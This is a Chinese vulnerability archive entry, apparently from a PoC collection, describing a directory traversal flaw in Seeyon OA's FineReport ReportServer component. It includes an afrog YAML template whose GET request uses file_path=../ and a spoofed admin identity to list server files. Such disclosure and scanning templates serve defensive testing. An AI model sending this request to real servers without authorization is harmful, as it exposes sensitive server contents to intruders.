---
title: 'seeyon-fanruan-report-server-directory-travesal: 致远OA 帆软组件 ReportServer 目录遍历漏洞'
cve: ''
severity: 高危
type: ''
vendor: 帆软
product: 帆软FineReport报表
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-fanruan-report-server-directory-travesal.yaml
biupoc_url: https://poc.biu.life/ti/O3SbNNM_yhaCWMDA7Fcq9Q2WIjVneAfASEalFu4tu3nwB58WXiU3GRrm_0dctEAM9R9al_CD0nsTL7wftV6uCNDwU1xOXEd4u1ihgTJrTciG4uawui8hwEcqgVL1WLmbpvkXvWHuDZMosEDmexqgXm897YHD-InGrD6U
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-%E5%B8%86%E8%BD%AF%E7%BB%84%E4%BB%B6-ReportServer-%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2437232
- https://github.com/emnmnmnmn/ZHIYUANOA_ReportServer
- https://www.ddpoc.com/poc/DVB-2022-3808.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/FineReport/FineReport%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
- https://stack.chaitin.com/tool/detail/99
- https://www.cnblogs.com/fuchangjiang/p/17866920.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/seeyon/seeyon-oa-reportserver-dir-traversal.yaml
- https://help.fanruan.com/finereport/edition-view-64033-0.html
---

# seeyon-fanruan-report-server-directory-travesal: 致远OA 帆软组件 ReportServer 目录遍历漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/O3SbNNM_yhaCWMDA7Fcq9Q2WIjVneAfASEalFu4tu3nwB58WXiU3GRrm_0dctEAM9R9al_CD0nsTL7wftV6uCNDwU1xOXEd4u1ihgTJrTciG4uawui8hwEcqgVL1WLmbpvkXvWHuDZMosEDmexqgXm897YHD-InGrD6U) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：帆软FineReport报表
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

致远OA 帆软组件 ReportServer接口存在目录遍历漏洞，攻击者通过漏洞可以获取服务器敏感信息title="致远A8-V5协同管理软件 V6.1sp1"

## PoC

```yaml
id: seeyon-fanruan-report-server-directory-travesal

info:
  name: 致远OA 帆软组件 ReportServer 目录遍历漏洞
  author: zan8in
  severity: high
  description: |
    致远OA 帆软组件 ReportServer接口存在目录遍历漏洞，攻击者通过漏洞可以获取服务器敏感信息
    title="致远A8-V5协同管理软件 V6.1sp1"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20%E5%B8%86%E8%BD%AF%E7%BB%84%E4%BB%B6%20ReportServer%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /seeyonreport/ReportServer?op=fs_remote_design&cmd=design_list_file&file_path=../&currentUserName=admin&currentUserId=1&isWebReport=true
    expression: response.status == 200 && response.body.bcontains(b'<NODES') && response.body.bcontains(b'</NODES>') && response.body.bcontains(b'xmlVersion') && response.body.bcontains(b'releaseVersion')
expression: r0()
```

独立文件：[`pocs/2025/2025_seeyon-fanruan-report-server-directory-travesal-致远oa-帆软组件-reportserver-目录遍历漏洞.yaml`](../../pocs/2025/2025_seeyon-fanruan-report-server-directory-travesal-致远oa-帆软组件-reportserver-目录遍历漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/seeyon-fanruan-report-server-directory-travesal.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-%E5%B8%86%E8%BD%AF%E7%BB%84%E4%BB%B6-ReportServer-%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2437232
- https://github.com/emnmnmnmn/ZHIYUANOA_ReportServer
- https://www.ddpoc.com/poc/DVB-2022-3808.html
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/FineReport/FineReport%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E/
- https://stack.chaitin.com/tool/detail/99
- https://www.cnblogs.com/fuchangjiang/p/17866920.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/seeyon/seeyon-oa-reportserver-dir-traversal.yaml
- https://help.fanruan.com/finereport/edition-view-64033-0.html
